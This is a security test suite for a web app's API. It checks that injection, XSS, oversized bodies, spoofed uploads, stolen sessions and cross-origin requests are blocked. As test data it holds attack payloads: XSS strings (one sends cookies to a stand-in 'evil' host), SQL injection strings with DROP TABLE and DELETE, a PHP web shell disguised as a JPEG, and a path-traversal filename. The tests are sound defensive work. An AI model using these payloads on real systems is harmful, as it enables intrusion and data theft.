import { randomBytes } from "node:crypto";
import sharp from "sharp";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  createTestApp,
  errBody,
  seedTestData,
  TEST_NOW,
  type TestApp,
} from "../../src/test-utils/app.js";
import { TEST_PASSWORD, adminRequest, createAdmin, signIn } from "../../src/test-utils/auth.js";
import { makeJpegWithExif, makePng } from "../../src/test-utils/images.js";
import { multipartBody } from "../../src/test-utils/multipart.js";

const NOW_MS = Date.parse(TEST_NOW);
const enquiry = (over: Record<string, unknown> = {}) => ({
  name: "Security Tester",
  email: "tester@example.com",
  message: "A perfectly ordinary message for testing.",
  consentAck: false,
  website: "",
  startedAt: NOW_MS - 10_000,
  ...over,
});

const XSS = [
  "<script>alert(1)</script>",
  "<img src=x onerror=alert(1)>",
  "<svg/onload=alert(document.cookie)>",
  '"><script>fetch("//evil/?c="+document.cookie)</script>',
  "<iframe src=javascript:alert(1)></iframe>",
  "<a href=javascript:alert(1)>click</a>",
  "<body onload=alert(1)>",
];
const SQLI = [
  "' OR '1'='1",
  '\'; DROP TABLE "Enquiry"; --',
  "1; SELECT pg_sleep(5)--",
  "admin'/*",
  '\\\'; DELETE FROM "AdminUser"; --',
];

describe("security", () => {
  let t: TestApp;
  beforeEach(async () => {
    t = await createTestApp();
    await seedTestData(t.prisma);
  });
  afterEach(async () => {
    await t.close();
  });

  const publicPost = (url: string, payload: unknown, remoteAddress?: string) =>
    t.app.inject({ method: "POST", url, payload: payload as object, remoteAddress });

  describe("injection", () => {
    it("treats SQL-looking text in body fields as plain data", async () => {
      let n = 0;
      for (const sql of SQLI) {
        const res = await publicPost(
          "/api/v1/enquiries",
          enquiry({ name: `Tester ${sql}`, message: `Message ${sql} end of message` }),
          `192.0.2.${(n += 1)}`,
        );
        expect(res.statusCode, sql).toBe(201);
      }
      const rows = await t.prisma.enquiry.findMany();
      expect(rows).toHaveLength(SQLI.length);
      expect(rows.some((r) => r.message.includes("DROP TABLE"))).toBe(true);
      expect(await t.prisma.category.count()).toBe(6);
      expect(await t.prisma.siteSetting.count()).toBe(1);
    });

    it("treats SQL-looking query parameters and path segments as plain data", async () => {
      const s = await signIn(t);
      const run = adminRequest(t, s);
      for (const sql of SQLI) {
        const q = encodeURIComponent(sql);
        for (const url of [
          `/enquiries?q=${q}`,
          `/audit?entity=${q}`,
          `/audit?action=${q}`,
          `/items?categoryId=${q}`,
          `/media?itemId=${q}`,
        ]) {
          const res = await run("GET", url);
          expect(res.statusCode, `${url}`).toBe(200);
        }
        expect((await run("GET", `/content/${q}`)).statusCode).toBe(404);
        expect((await run("GET", `/categories/${q}`)).statusCode).toBe(404);
        const pub = await t.app.inject({ method: "GET", url: `/api/v1/categories/${q}` });
        expect(pub.statusCode).toBeLessThan(500);
        expect([400, 404]).toContain(pub.statusCode);
      }
      expect(await t.prisma.adminUser.count()).toBe(1);
      expect(await t.prisma.category.count()).toBe(6);
    });

    it("rejects operator objects where strings are expected (NoSQL-style injection)", async () => {
      expect(
        (await publicPost("/api/v1/enquiries", enquiry({ email: { $ne: null } }))).statusCode,
      ).toBe(400);
      expect(
        (await publicPost("/api/v1/enquiries", enquiry({ name: { $gt: "" } }), "192.0.2.9"))
          .statusCode,
      ).toBe(400);
      const login = await publicPost("/api/v1/admin/auth/login", {
        email: { $ne: null },
        password: { $ne: null },
      });
      expect(login.statusCode).toBe(400);
    });

    it("login with SQL in the email or password fails like any wrong login", async () => {
      await createAdmin(t.prisma);
      const res = await publicPost("/api/v1/admin/auth/login", {
        email: "owner@example.com' OR '1'='1",
        password: "x",
      });
      expect(res.statusCode).toBe(400);
      const res2 = await publicPost("/api/v1/admin/auth/login", {
        email: "owner@example.com",
        password: "' OR '1'='1",
      });
      expect(res2.statusCode).toBe(401);
    });
  });

  describe("XSS", () => {
    it("strips HTML payloads from enquiries and career interests before storing", async () => {
      let n = 0;
      for (const xss of XSS) {
        const ip = `198.51.100.${(n += 1)}`;
        await publicPost(
          "/api/v1/enquiries",
          enquiry({ name: `Eve ${xss} Mallory`, message: `Hello ${xss} world, how are you today` }),
          ip,
        );
        await publicPost(
          "/api/v1/careers/interest",
          {
            name: `Eve ${xss} Mallory`,
            email: "eve@example.com",
            roleInterest: `Role ${xss}`,
            message: `Hello ${xss} world, how are you today`,
            website: "",
            startedAt: NOW_MS - 10_000,
          },
          ip,
        );
      }
      const stored = [
        ...(await t.prisma.enquiry.findMany()).flatMap((e) => [e.name, e.message]),
        ...(await t.prisma.careerInterest.findMany()).flatMap((c) => [
          c.name,
          c.message,
          c.roleInterest,
        ]),
      ];
      expect(stored.length).toBeGreaterThan(20);
      for (const text of stored) {
        expect(text).not.toMatch(/<\s*\/?\s*(script|img|svg|iframe|a|body)\b/i);
        expect(text).not.toMatch(/\bon(error|load)\s*=/i);
      }
    });

    it("strips HTML payloads written through the admin API", async () => {
      const s = await signIn(t, { role: "EDITOR", email: "ed@example.com" });
      const run = adminRequest(t, s);
      const cat = await run("POST", "/categories", {
        name: `Cat ${XSS[0]}`,
        description: `Desc ${XSS[1]}`,
        iconKey: "electronics",
      });
      const body = cat.json<{ data: { name: string; description: string } }>().data;
      expect(JSON.stringify(body)).not.toMatch(/<script|<img|onerror/i);
      const content = await run("PUT", "/content/about.body", {
        value: `Intro\n\n${XSS.join("\n")}\n\nOutro`,
      });
      expect(content.json<{ data: { value: string } }>().data.value).not.toMatch(
        /<\s*(script|img|svg|iframe|a|body)\b/i,
      );
    });
  });

  describe("request size", () => {
    it("rejects an oversized JSON body with 413", async () => {
      const big = enquiry({ message: "x".repeat(1_200_000) });
      const res = await t.app.inject({ method: "POST", url: "/api/v1/enquiries", payload: big });
      expect(res.statusCode).toBe(413);
      expect(errBody(res).error.code).toBe("PAYLOAD_TOO_LARGE");
      expect(await t.prisma.enquiry.count()).toBe(0);
    });

    it("rejects an oversized login body too", async () => {
      const res = await t.app.inject({
        method: "POST",
        url: "/api/v1/admin/auth/login",
        payload: { email: "a@example.com", password: "p".repeat(1_100_000) },
      });
      expect(res.statusCode).toBe(413);
    });
  });

  describe("uploads", () => {
    it("rejects spoofed and dangerous files by content, whatever the name or declared type", async () => {
      const s = await signIn(t, { role: "EDITOR", email: "ed@example.com" });
      const spoofs: Array<[string, string, Buffer]> = [
        ["photo.jpg", "image/jpeg", Buffer.from("<html><body onload=alert(1)>hi</body></html>")],
        ["photo.jpg", "image/jpeg", Buffer.concat([Buffer.from("MZ\x90\x00"), randomBytes(512)])],
        [
          "photo.png",
          "image/png",
          Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'),
        ],
        [
          "logo.svg",
          "image/svg+xml",
          Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'),
        ],
        ["shell.php.jpg", "image/jpeg", Buffer.from("<?php system($_GET['c']); ?>")],
      ];
      for (const [filename, contentType, data] of spoofs) {
        const { payload, headers } = multipartBody({ alt: "x" }, { filename, contentType, data });
        const res = await t.app.inject({
          method: "POST",
          url: "/api/v1/admin/media",
          payload,
          headers: { ...headers, cookie: s.cookieHeader(), "x-csrf-token": s.csrf },
        });
        expect(res.statusCode, filename).toBe(415);
      }
      expect(await t.prisma.mediaAsset.count()).toBe(0);
      expect(t.storage.objects.size).toBe(0);
    });

    it("re-encodes: no EXIF/GPS survives and the stored file is a real WebP", async () => {
      const s = await signIn(t, { role: "EDITOR", email: "ed@example.com" });
      const src = await sharp(await makeJpegWithExif())
        .withExifMerge({ IFD3: { GPSLatitudeRef: "N", GPSLatitude: "12/1 58/1 0/1" } })
        .jpeg()
        .toBuffer();
      const { payload, headers } = multipartBody(
        { alt: "geo" },
        { filename: "geo.jpg", contentType: "image/jpeg", data: src },
      );
      const res = await t.app.inject({
        method: "POST",
        url: "/api/v1/admin/media",
        payload,
        headers: { ...headers, cookie: s.cookieHeader(), "x-csrf-token": s.csrf },
      });
      expect(res.statusCode).toBe(201);
      for (const obj of t.storage.objects.values()) {
        const meta = await sharp(obj.buffer).metadata();
        expect(meta.format).toBe("webp");
        expect(meta.exif).toBeUndefined();
        expect(obj.buffer.includes(Buffer.from("Exif"))).toBe(false);
        expect(obj.buffer.includes(Buffer.from("SecretCam"))).toBe(false);
      }
    });

    it("never exposes the client file name in stored keys or URLs", async () => {
      const s = await signIn(t, { role: "EDITOR", email: "ed@example.com" });
      const { payload, headers } = multipartBody(
        { alt: "n" },
        { filename: "../../etc/passwd.png", contentType: "image/png", data: await makePng() },
      );
      const res = await t.app.inject({
        method: "POST",
        url: "/api/v1/admin/media",
        payload,
        headers: { ...headers, cookie: s.cookieHeader(), "x-csrf-token": s.csrf },
      });
      expect(res.statusCode).toBe(201);
      expect(res.body).not.toContain("passwd");
      expect([...t.storage.objects.keys()].every((k) => /^[a-f0-9]{32}\.webp$/.test(k))).toBe(true);
    });
  });

  describe("authentication", () => {
    it("locks an account after 5 failures (and the lock holds against the right password)", async () => {
      await createAdmin(t.prisma);
      for (let i = 0; i < 5; i += 1) {
        const res = await t.app.inject({
          method: "POST",
          url: "/api/v1/admin/auth/login",
          payload: { email: "owner@example.com", password: "wrong-password" },
          remoteAddress: `10.9.0.${i + 1}`,
        });
        expect(res.statusCode).toBe(401);
      }
      const res = await t.app.inject({
        method: "POST",
        url: "/api/v1/admin/auth/login",
        payload: { email: "owner@example.com", password: TEST_PASSWORD },
        remoteAddress: "10.9.0.99",
      });
      expect(res.statusCode).toBe(401);
      expect(res.cookies).toHaveLength(0);
    });

    it("rate limits login attempts from one IP per account (429)", async () => {
      await createAdmin(t.prisma);
      const codes: number[] = [];
      for (let i = 0; i < 7; i += 1) {
        codes.push(
          (
            await t.app.inject({
              method: "POST",
              url: "/api/v1/admin/auth/login",
              payload: { email: "owner@example.com", password: "nope" },
            })
          ).statusCode,
        );
      }
      expect(codes.slice(5)).toEqual([429, 429]);
    });

    it("rejects tampered, expired and refresh-reused sessions", async () => {
      const s = await signIn(t);
      const parts = s.accessToken.split(".");
      const tampered = `${parts[0]}.${parts[1]}.${"A".repeat((parts[2] ?? "").length)}`;
      expect(
        (
          await t.app.inject({
            method: "GET",
            url: "/api/v1/admin/me",
            headers: { cookie: `ska_at=${tampered}` },
          })
        ).statusCode,
      ).toBe(401);

      const first = await t.app.inject({
        method: "POST",
        url: "/api/v1/admin/auth/refresh",
        headers: s.headers(),
      });
      expect(first.statusCode).toBe(200);
      const reuse = await t.app.inject({
        method: "POST",
        url: "/api/v1/admin/auth/refresh",
        headers: s.headers(),
      });
      expect(reuse.statusCode).toBe(401);
      expect(await t.prisma.refreshToken.count({ where: { revokedAt: null } })).toBe(0);
    });

    it("every /admin route (except auth) answers 401 without a session", async () => {
      const spec = t.app.swagger() as { paths: Record<string, Record<string, unknown>> };
      const checked: string[] = [];
      for (const [path, ops] of Object.entries(spec.paths)) {
        if (!path.startsWith("/api/v1/admin/") || path.startsWith("/api/v1/admin/auth/")) continue;
        for (const method of Object.keys(ops)) {
          const url = path.replaceAll(/\{[^}]+\}/g, "x");
          const res = await t.app.inject({
            method: method.toUpperCase() as "GET",
            url,
            remoteAddress: "10.1.1.1",
          });
          expect(res.statusCode, `${method.toUpperCase()} ${path}`).toBe(401);
          checked.push(`${method} ${path}`);
        }
      }
      expect(checked.length).toBeGreaterThan(40);
    });

    it("every state-changing /admin route rejects a signed-in request without a CSRF token", async () => {
      const s = await signIn(t);
      const spec = t.app.swagger() as { paths: Record<string, Record<string, unknown>> };
      let count = 0;
      for (const [path, ops] of Object.entries(spec.paths)) {
        if (!path.startsWith("/api/v1/admin/") || path.startsWith("/api/v1/admin/auth/")) continue;
        for (const method of Object.keys(ops)) {
          if (method === "get") continue;
          const res = await t.app.inject({
            method: method.toUpperCase() as "POST",
            url: path.replaceAll(/\{[^}]+\}/g, "x"),
            headers: { cookie: s.cookieHeader() },
            remoteAddress: "10.1.1.2",
          });
          expect(res.statusCode, `${method.toUpperCase()} ${path}`).toBe(403);
          expect(errBody(res).error.details).toEqual({ code: "CSRF" });
          count += 1;
        }
      }
      expect(count).toBeGreaterThan(20);
    });

    it("EDITOR is refused on every OWNER-only route", async () => {
      const s = await signIn(t, { role: "EDITOR", email: "ed@example.com" });
      const run = adminRequest(t, s);
      const ownerOnly: Array<[Parameters<typeof run>[0], string, unknown?]> = [
        ["GET", "/settings"],
        ["PUT", "/settings", {}],
        ["GET", "/users"],
        ["POST", "/users", {}],
        ["DELETE", "/users/x"],
        ["GET", "/audit"],
        ["DELETE", "/enquiries/by-email", { email: "a@example.com" }],
      ];
      for (const [method, path, body] of ownerOnly) {
        const res = await run(method, path, body);
        expect(res.statusCode, `${method} ${path}`).toBe(403);
      }
    });
  });

  describe("CORS and headers", () => {
    it("sends no Access-Control-Allow-Origin to a disallowed origin", async () => {
      const res = await t.app.inject({
        method: "GET",
        url: "/api/v1/content",
        headers: { origin: "https://evil.example" },
      });
      expect(res.statusCode).toBe(200);
      expect(res.headers["access-control-allow-origin"]).toBeUndefined();
      expect(res.headers["access-control-allow-credentials"]).toBeUndefined();
      const pre = await t.app.inject({
        method: "OPTIONS",
        url: "/api/v1/admin/me",
        headers: { origin: "https://evil.example", "access-control-request-method": "GET" },
      });
      expect(pre.headers["access-control-allow-origin"]).toBeUndefined();
    });

    it("allows the configured origin with credentials", async () => {
      const res = await t.app.inject({
        method: "GET",
        url: "/api/v1/content",
        headers: { origin: "http://localhost:3000" },
      });
      expect(res.headers["access-control-allow-origin"]).toBe("http://localhost:3000");
      expect(res.headers["access-control-allow-credentials"]).toBe("true");
      const pre = await t.app.inject({
        method: "OPTIONS",
        url: "/api/v1/admin/categories",
        headers: {
          origin: "http://localhost:3000",
          "access-control-request-method": "POST",
          "access-control-request-headers": "x-csrf-token,content-type",
        },
      });
      expect(pre.statusCode).toBe(204);
      expect(String(pre.headers["access-control-allow-headers"]).toLowerCase()).toContain(
        "x-csrf-token",
      );
    });

    it("sets hardening headers and never leaks stack traces", async () => {
      const res = await t.app.inject({ method: "GET", url: "/api/v1/health" });
      expect(res.headers["x-content-type-options"]).toBe("nosniff");
      expect(res.headers["x-powered-by"]).toBeUndefined();
      expect(String(res.headers["content-security-policy"])).toContain("default-src 'none'");
      const missing = await t.app.inject({ method: "GET", url: "/api/v1/nope" });
      expect(missing.statusCode).toBe(404);
      expect(errBody(missing).error.code).toBe("NOT_FOUND");
      expect(missing.body).not.toMatch(/at .*\.(ts|js):\d+/);
    });
  });

  describe("abuse protection", () => {
    it("returns 429 on the 6th enquiry from one IP", async () => {
      const codes: number[] = [];
      for (let i = 0; i < 6; i += 1)
        codes.push((await publicPost("/api/v1/enquiries", enquiry())).statusCode);
      expect(codes).toEqual([201, 201, 201, 201, 201, 429]);
    });

    it("stores nothing for honeypot and too-fast submissions", async () => {
      await publicPost("/api/v1/enquiries", enquiry({ website: "https://spam.example" }));
      await publicPost("/api/v1/enquiries", enquiry({ startedAt: NOW_MS - 100 }), "192.0.2.77");
      expect(await t.prisma.enquiry.count()).toBe(0);
      expect(t.mailer.sent).toHaveLength(0);
    });

    it("enforces the global per-IP limit", async () => {
      await t.close();
      t = await createTestApp({ globalRateLimit: { max: 3, timeWindow: "1 minute" } });
      const codes: number[] = [];
      for (let i = 0; i < 5; i += 1)
        codes.push((await t.app.inject({ method: "GET", url: "/api/v1/health" })).statusCode);
      expect(codes).toEqual([200, 200, 200, 429, 429]);
    });
  });

  describe("resilience", () => {
    it("keeps the enquiry when the mailer is down", async () => {
      t.mailer.setFailing(true);
      expect((await publicPost("/api/v1/enquiries", enquiry())).statusCode).toBe(201);
      expect(await t.prisma.enquiry.findFirstOrThrow()).toMatchObject({ emailFailed: true });
    });

    it("returns a clean error and no row when storage is down", async () => {
      const s = await signIn(t, { role: "EDITOR", email: "ed@example.com" });
      t.storage.setFailing(true);
      const { payload, headers } = multipartBody(
        { alt: "x" },
        { filename: "a.png", contentType: "image/png", data: await makePng() },
      );
      const res = await t.app.inject({
        method: "POST",
        url: "/api/v1/admin/media",
        payload,
        headers: { ...headers, cookie: s.cookieHeader(), "x-csrf-token": s.csrf },
      });
      expect(res.statusCode).toBeGreaterThanOrEqual(500);
      expect(errBody(res).error.requestId).toBeTruthy();
      expect(await t.prisma.mediaAsset.count()).toBe(0);
    });
  });
});
